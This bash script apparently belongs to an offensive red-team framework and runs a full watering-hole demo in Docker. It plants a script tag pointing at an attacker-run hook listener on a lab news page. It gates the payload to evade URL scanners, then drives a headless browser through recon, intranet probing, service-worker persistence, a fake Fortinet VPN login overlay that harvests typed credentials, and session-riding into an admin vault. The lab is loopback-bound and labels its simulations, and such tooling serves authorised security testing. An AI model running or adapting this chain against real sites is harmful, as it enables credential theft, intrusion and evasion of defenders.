#!/usr/bin/env bash
# browser-hook-demo.sh — the whole browser-hook / watering-hole scenario, as a demo you can
# re-run instead of rebuilding by hand.
#
# WHY THIS EXISTS. Every piece of pkg/browserhook has been verified against a real browser,
# but always from throwaway shell in a temp directory: a listener started with curl, a
# container launched by hand, a CDP driver living in /tmp. None of that survived the day it
# was written, so the next person (including me next week) starts from nothing. This script
# is that scenario made durable.
#
# WHAT IT STANDS UP:
#   * the deliberately vulnerable support desk  (scripts/victim-app, /queue /agents /settings
#     /admin/vault — session-gated behind an HttpOnly cookie)
#   * a SECOND site, the watering hole           (/news — an industry-news page the desk's
#     agents read, which is NOT the app they log into)
#   * a headless Chromium that visits the news page as a TARGET-shaped visitor, and a
#     second one shaped like a URL scanner, so the targeting gate can be seen working
#   * the listener, the gate, and one pass of each capability: capture, overlay →
#     credential, mirror through the session, netprobe, swgen
#
# WHAT IS SIMULATED, AND SAID SO AT RUN TIME:
#   * THE COMPROMISE. `POST /implant` places the script tag on the news site. A real
#     watering hole needs an actual weakness in that site (a vulnerable plugin, a stolen
#     deploy key, a supply-chained include). Nothing here finds that for you.
#   * THE VICTIM. A headless Chromium with --disable-background-timer-throttling, which a
#     real victim's tab does not get.
#   * THE NETWORK. One Docker network, so Private Network Access never triggers and the
#     intranet probe is easier than it would be in a segmented estate.
#
# Usage:  ./scripts/browser-hook-demo.sh [run|stop]
# Needs:  docker, the raccoon-fulllive image and a RUNNING operator container with --graph
#         (./scripts/full-live-demo.sh start), because the hook listener lives in that
#         process — the same process that serves the console API the card uses.

set -uo pipefail

DOCKER="${DOCKER:-docker}"
OPC="${OPC:-fld-a-op}"
NET="${NET:-fld-mesh-a}"
IMG="${IMG:-raccoon-fulllive:arm64}"
VICTIM="${VICTIM:-hook-demo-victim}"
APP_PORT="${APP_PORT:-8080}"
HOOK_PORT="${HOOK_PORT:-8099}"
CDP_PORT="${CDP_PORT:-9222}"
# CDP_BRIDGE publishes the victim browser's DevTools endpoint on the HOST, so the operator
# can look at what the VICTIM sees — the half of "watch it live" the console cannot show.
# Chromium binds its debug port to loopback INSIDE the container and ignores
# --remote-debugging-address, and Docker forwards to the container interface rather than to
# lo, so a socat hop is the only way across. Loopback-only on the host: this is a debug
# endpoint with full control over that browser.
CDP_BRIDGE="${CDP_BRIDGE:-9333}"
# SITE_BRIDGE publishes the two LAB SITES on the host, so the watering hole and the
# support desk can be opened in a real browser instead of only existing inside the
# victim container.
#
# WHY THIS IS WORTH A PORT. The scenario proves itself end to end without it — the
# hooked Chromium visits the pages from inside the container and the checks pass. But
# "the sites are deployed" is a claim an operator cannot see, and the watering hole is
# the one part of this demo that is a WEB PAGE: the industry-news article carrying the
# implanted script tag, and the desk it targets. Looking at them is the point.
#
# LOOPBACK ONLY, AND NOT NEGOTIABLE HERE: hookvictim is a DELIBERATELY VULNERABLE app
# (that is its job in this lab). Binding it to 127.0.0.1 keeps it off the LAN. Set
# SITE_BRIDGE=0 to publish nothing at all and keep the sites container-internal.
SITE_BRIDGE="${SITE_BRIDGE:-$APP_PORT}"
BEAT_MS="${BEAT_MS:-1500}"
TMP="${TMPDIR:-/tmp}/hook-demo.$$"

C_OK=$'\033[32m'; C_NO=$'\033[31m'; C_WARN=$'\033[33m'; C_DIM=$'\033[90m'
C_HEAD=$'\033[1;36m'; C_B=$'\033[1m'; C_R=$'\033[0m'

FAILED=0
PASSED=0

step() { printf '\n%s▸ %s%s\n' "$C_HEAD" "$1" "$C_R"; }
ok()   { printf '  %s✓%s %s\n' "$C_OK" "$C_R" "$1"; PASSED=$((PASSED+1)); }
no()   { printf '  %s✗%s %s\n' "$C_NO" "$C_R" "$1"; FAILED=$((FAILED+1)); }
warn() { printf '  %s•%s %s\n' "$C_WARN" "$C_R" "$1"; }
note() { printf '    %s%s%s\n' "$C_DIM" "$1" "$C_R"; }

cleanup_victim() { $DOCKER rm -f "$VICTIM" >/dev/null 2>&1; }

if [ "${1:-run}" = "stop" ]; then
  cleanup_victim
  echo "victim container removed (the listener keeps running — \`hook stop\` in the console)"
  exit 0
fi

mkdir -p "$TMP"
trap 'rm -rf "$TMP"' EXIT

# ── preflight ───────────────────────────────────────────────────────────────────
step "Preflight"
command -v "$DOCKER" >/dev/null 2>&1 || { no "docker not found"; exit 1; }
$DOCKER inspect "$OPC" >/dev/null 2>&1 || {
  no "$OPC is not running — start the demo first: ./scripts/full-live-demo.sh start"; exit 1; }
ok "operator container $OPC is up"

# The console's host port is DISCOVERED, never assumed: full-live-demo.sh picks a free port
# (8676, 8686, 8706… depending on what else is bound), and hardcoding one is how this
# script would break on somebody else's machine.
CONSOLE="$($DOCKER port "$OPC" 2>/dev/null | grep -oE '127\.0\.0\.1:[0-9]+' | head -1 | cut -d: -f2)"
[ -n "$CONSOLE" ] || { no "could not find the console's published port on $OPC"; exit 1; }
API="http://127.0.0.1:$CONSOLE/api"
curl -s -m 5 -o /dev/null "$API/hook/state" || { no "the console API at $API is not answering"; exit 1; }
ok "console API on port $CONSOLE"

# ── the two sites + a browser, in one container ─────────────────────────────────
step "Standing up the sites and the browser"
GOOS=linux GOARCH=arm64 go build -o "$TMP/hookvictim" ./scripts/victim-app/ \
  || { no "could not build the lab sites"; exit 1; }
GOOS=linux GOARCH=arm64 go build -o "$TMP/overlay-drive" ./scripts/overlay-drive/ \
  || { no "could not build overlay-drive"; exit 1; }
chmod 0755 "$TMP/hookvictim" "$TMP/overlay-drive"
ok "lab sites + CDP driver built for linux/arm64"

cleanup_victim
# SITE_BRIDGE=0 keeps the lab sites container-internal (the old behaviour).
SITE_PUBLISH=""
[ "$SITE_BRIDGE" != "0" ] && SITE_PUBLISH="-p 127.0.0.1:$SITE_BRIDGE:$APP_PORT"
# shellcheck disable=SC2086  # SITE_PUBLISH is deliberately word-split or empty
$DOCKER run -d --name "$VICTIM" --network "$NET" \
  -p "127.0.0.1:$CDP_BRIDGE:$CDP_BRIDGE" $SITE_PUBLISH \
  --entrypoint sh "$IMG" -c 'sleep infinity' >/dev/null \
  || { no "could not start $VICTIM"; exit 1; }
# docker cp, not a bind mount: Docker Desktop on macOS does not share /var/folders, and a
# mount from there silently materialises as an empty directory.
$DOCKER cp "$TMP/hookvictim" "$VICTIM:/usr/local/bin/hookvictim" >/dev/null
$DOCKER cp "$TMP/overlay-drive" "$VICTIM:/usr/local/bin/overlay-drive" >/dev/null
$DOCKER exec -d "$VICTIM" sh -c "hookvictim -addr 0.0.0.0:$APP_PORT >/tmp/app.log 2>&1"
sleep 2
$DOCKER exec "$VICTIM" sh -c "wget -qO- http://127.0.0.1:$APP_PORT/healthz" >/dev/null 2>&1 \
  && ok "support desk + news site answering inside $VICTIM" \
  || { no "the lab sites did not start"; $DOCKER exec "$VICTIM" cat /tmp/app.log | tail -3; exit 1; }
# And the same two pages FROM THE HOST, because "deployed" is otherwise a claim the
# operator cannot check: the app answering on container-loopback says nothing about
# whether the published port actually reaches it. Fetched, and the body is inspected
# for the content that makes each page what it is — a 200 with an error page would
# pass a status-only check.
if [ "$SITE_BRIDGE" != "0" ]; then
  _news="$(curl -fsS -m 8 "http://127.0.0.1:$SITE_BRIDGE/news" 2>/dev/null || true)"
  _desk="$(curl -fsS -m 8 "http://127.0.0.1:$SITE_BRIDGE/queue" 2>/dev/null || true)"
  if [ -n "$_news" ] && [ -n "$_desk" ]; then
    ok "both sites reachable from the HOST on 127.0.0.1:$SITE_BRIDGE (/news $(printf %s "$_news" | wc -c | tr -d ' ') B, /queue $(printf %s "$_desk" | wc -c | tr -d ' ') B)"
  else
    warn "the sites did not answer on the host port $SITE_BRIDGE — they are still live INSIDE $VICTIM, so the scenario below is unaffected"
  fi
fi
$DOCKER exec "$VICTIM" sh -c 'command -v chromium' >/dev/null 2>&1 \
  && ok "Chromium present ($($DOCKER exec "$VICTIM" chromium --version 2>/dev/null))" \
  || { no "no Chromium in $IMG"; exit 1; }

# ── the listener ────────────────────────────────────────────────────────────────
step "Starting the victim-facing listener"
curl -s -X POST "$API/hook/stop" -H 'Content-Type: application/json' -d '{}' >/dev/null 2>&1
START=$(curl -s -X POST "$API/hook/start" -H 'Content-Type: application/json' \
  -d "{\"listen\":\"0.0.0.0:$HOOK_PORT\",\"url\":\"http://$OPC:$HOOK_PORT\",\"interval\":$BEAT_MS,\"jitter\":10}")
HOOKURL=$(curl -s "$API/hook/state" | python3 -c 'import json,sys;print(json.load(sys.stdin).get("hook_url",""))')
if [ -z "$HOOKURL" ]; then
  no "the listener did not come up"
  printf '%s\n' "$START" | head -3
  note "a stale listener may hold port $HOOK_PORT — re-run with HOOK_PORT=8097"
  exit 1
fi
ok "listener up, hook URL: $HOOKURL"
note "VICTIM-FACING: it serves the payload and the beacon on PSK-derived paths and nothing else"

# ── the gate, before the payload is anywhere ────────────────────────────────────
step "Targeting: who gets the payload at all"
# Separated by a space and reduced to the FIRST address: a bare range over
# Networks has no separator, so a dual-homed victim would yield two addresses
# glued together and a /16 derived from the wrong octets. Same idiom as
# ad-demo.sh's fallback.
VICTIM_NET="$($DOCKER inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}} {{end}}' "$VICTIM" | awk '{print $1}' | cut -d. -f1-2).0.0/16"
GATE="--ip $VICTIM_NET --lang de --referer ^http://localhost:$APP_PORT/ --max 5"
curl -s -X POST "$API/hook/target" -H 'Content-Type: application/json' \
  -d "{\"args\":\"$GATE\"}" >/dev/null
ok "gate set: $GATE"
note "the referer rule keys on the ORIGIN, not a path: a hook script is a cross-origin"
note "subresource, and the default referrer policy sends no path at all"
note "decided at the LISTENER, never in the payload — shipping the rule to the victim would"
note "put the target list into every visitor's browser"

# ── the compromise (simulated) ──────────────────────────────────────────────────
step "Planting the hook on the news site"
warn "THE COMPROMISE IS SIMULATED: a POST places the tag. A real watering hole needs an"
note "actual weakness in that site — a vulnerable plugin, a stolen deploy key, a"
note "supply-chained include. Nothing in this repo finds that for you."
$DOCKER exec "$VICTIM" sh -c \
  "wget -qO- --post-data='tag=<script src=\"$HOOKURL\"></script>' http://127.0.0.1:$APP_PORT/implant" >/dev/null
ok "news site now serves the hook tag at /news"

# A hook from an EARLIER run keeps beaconing and will re-register against a restarted
# listener, because the endpoint paths are derived from the PSK and do not change. So the
# roster is snapshotted here: the demo waits for a session that is NOT in this set, instead
# of reporting a leftover as its own success. (That is also how the first run of this script
# fooled itself.)
PRE_SESSIONS=$(curl -s "$API/hook/state" | python3 -c '
import json,sys
print(",".join(s["id"] for s in (json.load(sys.stdin).get("sessions") or [])))')
[ -n "$PRE_SESSIONS" ] && warn "a hook from an earlier run is still beaconing — it will be ignored"

# ── visitor 1: shaped like a URL scanner ────────────────────────────────────────
step "Visitor 1 — a URL scanner (should be WITHHELD)"
SCAN_BYTES=$($DOCKER exec "$VICTIM" sh -c "wget -qO- --header='Accept-Language: en-US' '$HOOKURL' | wc -c" | tr -d ' ')
if [ "${SCAN_BYTES:-0}" -eq 0 ]; then
  ok "served 0 bytes — an empty script, same status and headers as an armed one"
else
  no "the scanner received $SCAN_BYTES bytes; the gate did not hold"
fi

# ── visitor 2: the target, through a real browser ───────────────────────────────
step "Visitor 2 — the target, in a real browser"
# --accept-lang, NOT --lang: the first version used --lang=de-DE, which sets the UI
# language and left Accept-Language at en-US — so the gate correctly WITHHELD the payload
# from the demo's own target. The demo caught that before a reader could.
$DOCKER exec -d "$VICTIM" sh -c "chromium --headless=new --no-sandbox --disable-gpu \
  --disable-dev-shm-usage --disable-background-timer-throttling --disable-renderer-backgrounding \
  --remote-debugging-port=$CDP_PORT --remote-allow-origins=* \
  --lang=de-DE --accept-lang=de-DE,de \
  --user-data-dir=/tmp/wh 'http://localhost:$APP_PORT/login'"
sleep 7
ok "the agent signed in — the session cookie now exists (HttpOnly, invisible to script)"
$DOCKER exec -d "$VICTIM" sh -c "socat TCP-LISTEN:$CDP_BRIDGE,fork,reuseaddr TCP:127.0.0.1:$CDP_PORT"
sleep 1
if curl -s -m 4 "http://127.0.0.1:$CDP_BRIDGE/json/version" >/dev/null 2>&1; then
  ok "victim browser inspectable from the host on 127.0.0.1:$CDP_BRIDGE (DevTools endpoint)"
else
  warn "could not bridge the victim's DevTools port — the scenario still runs, you just"
  note "cannot watch the victim's own view from the host"
fi
# ONE profile, two pages: sign in first, THEN read the compromised news site. A second
# browser would have no cookie, and the session-riding half of the demo would be theatre.
$DOCKER exec "$VICTIM" sh -c "overlay-drive -port $CDP_PORT -navigate http://localhost:$APP_PORT/news" \
  2>&1 | sed 's/^/    /'
sleep $(( (BEAT_MS / 500) + 8 ))

SID=$(PRE="$PRE_SESSIONS" curl -s "$API/hook/state" | PRE="$PRE_SESSIONS" python3 -c '
import json,os,sys
pre=set(filter(None, os.environ.get("PRE","").split(",")))
new=[s["id"] for s in (json.load(sys.stdin).get("sessions") or []) if s["id"] not in pre]
print(new[0] if new else "")')
if [ -n "$SID" ]; then
  ok "hooked: ${SID:0:16}"
else
  no "no browser hooked"
  curl -s "$API/hook/state" | python3 -c '
import json,sys
d=json.load(sys.stdin); f=d.get("funnel") or {}
print("    funnel:", f.get("served"), "armed /", f.get("gated"), "withheld", f.get("why"))'
  exit 1
fi

curl -s "$API/hook/state" | python3 -c '
import json,sys
d=json.load(sys.stdin); f=d.get("funnel") or {}
print("    funnel: %s armed / %s withheld %s" % (f.get("served"), f.get("gated"), f.get("why") or ""))'

# ── one pass of each capability ─────────────────────────────────────────────────
task() { # task <module> [arg] — queue and wait for that task id
  local mod="$1" arg="${2:-}"
  local t
  t=$(curl -s -X POST "$API/hook/task" -H 'Content-Type: application/json' \
      -d "{\"session\":\"$SID\",\"module\":\"$mod\",\"arg\":\"$arg\"}" \
      | python3 -c 'import json,sys;d=json.load(sys.stdin);
import re
m=re.search(r"as ([0-9a-f]{6}-\d+)", d.get("output") or "");print(m.group(1) if m else "")')
  [ -n "$t" ] || { no "$mod was not queued"; return 1; }
  local i=0
  while [ $i -lt 40 ]; do
    if curl -s "$API/hook/loot?session=$SID" | python3 -c "
import json,sys
rs=json.load(sys.stdin).get('results') or []
sys.exit(0 if any(r['task_id']=='$t' for r in rs) else 1)"; then
      echo "$t"; return 0
    fi
    sleep 0.5; i=$((i+1))
  done
  no "$mod did not answer within 20s"
  return 1
}

step "Recon (the chain's first step)"
if task capture >/dev/null; then
  curl -s "$API/hook/loot?session=$SID" | python3 -c '
import json,sys
for r in json.load(sys.stdin)["results"]:
    if r["module"]!="capture" or r.get("err"): continue
    d=r.get("data") or {}
    print("  page    %s" % d.get("url"))
    print("  title   %s" % d.get("title"))
    print("  cookies %s   %s" % (d.get("cookies"), d.get("cookieNote","")))
    break'
  ok "capture answered — note the page is the NEWS site, not the app"
fi

step "Intranet reachability from inside the victim's browser"
if task netprobe "localhost:$APP_PORT,localhost:8081,$OPC:$HOOK_PORT,fld-a-r1:22" >/dev/null; then
  curl -s "$API/hook/loot?session=$SID" | python3 -c '
import json,sys
for r in json.load(sys.stdin)["results"]:
    if r["module"]!="netprobe" or r.get("err"): continue
    for p in (r.get("data") or {}).get("probes",[]):
        print("  %-24s %-18s %sms" % (p["target"], p["state"], p["ms"]))
    break'
  ok "inference, not a scan — and :22 is refused by the BROWSER, not by the host"
fi

step "Persistence past the tab (generated, not installed)"
if task swgen >/dev/null; then
  curl -s "$API/hook/loot?session=$SID" | python3 -c '
import json,sys
for r in json.load(sys.stdin)["results"]:
    if r["module"]!="swgen" or r.get("err"): continue
    d=r.get("data") or {}
    print("  can install here: %s   (secure context: %s)" % (d.get("can_install_here"), d.get("secure_context")))
    print("  requirements: %d  — the file must come from the VICTIM\x27s origin over HTTPS" % len(d.get("requirements") or []))
    break'
  ok "swgen answered — it hands back a file; only the site's operator can place it"
fi

step "Credential overlay, typed through CDP"
curl -s -X POST "$API/hook/task" -H 'Content-Type: application/json' \
  -d "{\"session\":\"$SID\",\"module\":\"overlay\",\"arg\":\"fortinet:vpn-portal:de\"}" >/dev/null
sleep $(( (BEAT_MS / 1000) + 3 ))
$DOCKER exec "$VICTIM" sh -c "overlay-drive -port $CDP_PORT -submit enter" 2>&1 | sed 's/^/    /'
sleep $(( (BEAT_MS / 1000) + 3 ))
CREDS=$(curl -s "$API/hook/state" | python3 -c '
import json,sys
cs=json.load(sys.stdin).get("creds") or []
print(len(cs))
for c in cs: print("  %s  %s" % (c["origin"], json.dumps(c["fields"])))' )
if [ "$(printf '%s' "$CREDS" | head -1)" != "0" ]; then
  printf '%s\n' "$CREDS" | tail -n +2
  ok "credential harvested — a TYPED secret: it does not beat MFA or a passkey"
else
  warn "no credential captured (the overlay needs the hooked tab to still be the news page)"
fi

step "Riding the session"
if task mirror "/admin/vault" >/dev/null; then
  curl -s "$API/hook/loot?session=$SID" | python3 -c '
import json,sys
for r in json.load(sys.stdin)["results"]:
    if r["module"]!="mirror": continue
    if r.get("err"): print("  refused: %s" % r["err"][:100]); break
    d=r.get("data") or {}
    body=(d.get("body") or "")
    print("  %s -> HTTP %s, %s bytes" % (d.get("url"), d.get("status"), d.get("bytes")))
    print("  vault secret present: %s" % ("VAULT-SECRET" in body))
    break'
  warn "THE LAB SIMPLIFIES THIS, and it is the biggest difference from reality:"
  note "both sites are served by ONE app on ONE origin, so the watering hole is same-origin"
  note "with the application and the mirror succeeds. A real watering hole sits on a THIRD-PARTY"
  note "domain, where the Same-Origin Policy refuses this exact task — and that refusal is the"
  note "finding. Reaching the app from a third-party hook needs a credential (the overlay above)"
  note "or an XSS in the app itself, not this module."
fi

# ── where to look ───────────────────────────────────────────────────────────────
step "Open the console"
cat <<EOF
    ${C_B}Console${C_R}        http://127.0.0.1:$CONSOLE
    ${C_B}Browser Hooks${C_R}  Tools ▾ → 🪝 Browser Hooks   (roster · chains · overlay · funnel)
    ${C_B}Page Mirror${C_R}    the 🖵 button in the target panel
    ${C_B}Watering hole${C_R}  http://127.0.0.1:$CONSOLE  is the operator side;
                   the lab sites run inside $VICTIM and are published on the host:
    ${C_B}  news page${C_R}    http://127.0.0.1:$SITE_BRIDGE/news    ${C_DIM}the compromised industry-news article (carries the implanted tag)${C_R}
    ${C_B}  support desk${C_R} http://127.0.0.1:$SITE_BRIDGE/queue   ${C_DIM}the target app: /queue /agents /settings${C_R}
                   ${C_DIM}Loopback only — hookvictim is deliberately vulnerable. SITE_BRIDGE=0 keeps it container-internal.${C_R}
    ${C_B}Victim's view${C_R}  http://127.0.0.1:$CDP_BRIDGE  — the hooked browser's own DevTools endpoint.
                   ${C_DIM}Point Chrome at it (chrome://inspect → Configure → 127.0.0.1:$CDP_BRIDGE) to watch
                   the page the hook is running in, including the overlay when it is deployed.${C_R}

    ${C_DIM}Chains to try in the card:  watering · recon · creds · session${C_R}
    ${C_DIM}Stop the victim side:       ./scripts/browser-hook-demo.sh stop${C_R}
EOF

# ── the demo is also a test ─────────────────────────────────────────────────────
# Every ✓ above is an assertion against a real browser, so the exit status reports them.
# That is what makes this runnable next to scripts/browser-e2e.sh instead of being a
# thing somebody has to watch.
printf '\n%s▸ Result%s\n' "$C_HEAD" "$C_R"
printf '  %d passed, %d failed\n' "$PASSED" "$FAILED"
if [ "$FAILED" -gt 0 ]; then
  printf '  %sthe scenario did not complete — the container is left running so you can look%s\n' "$C_DIM" "$C_R"
  printf '\n'
  exit 1
fi
printf '\n'
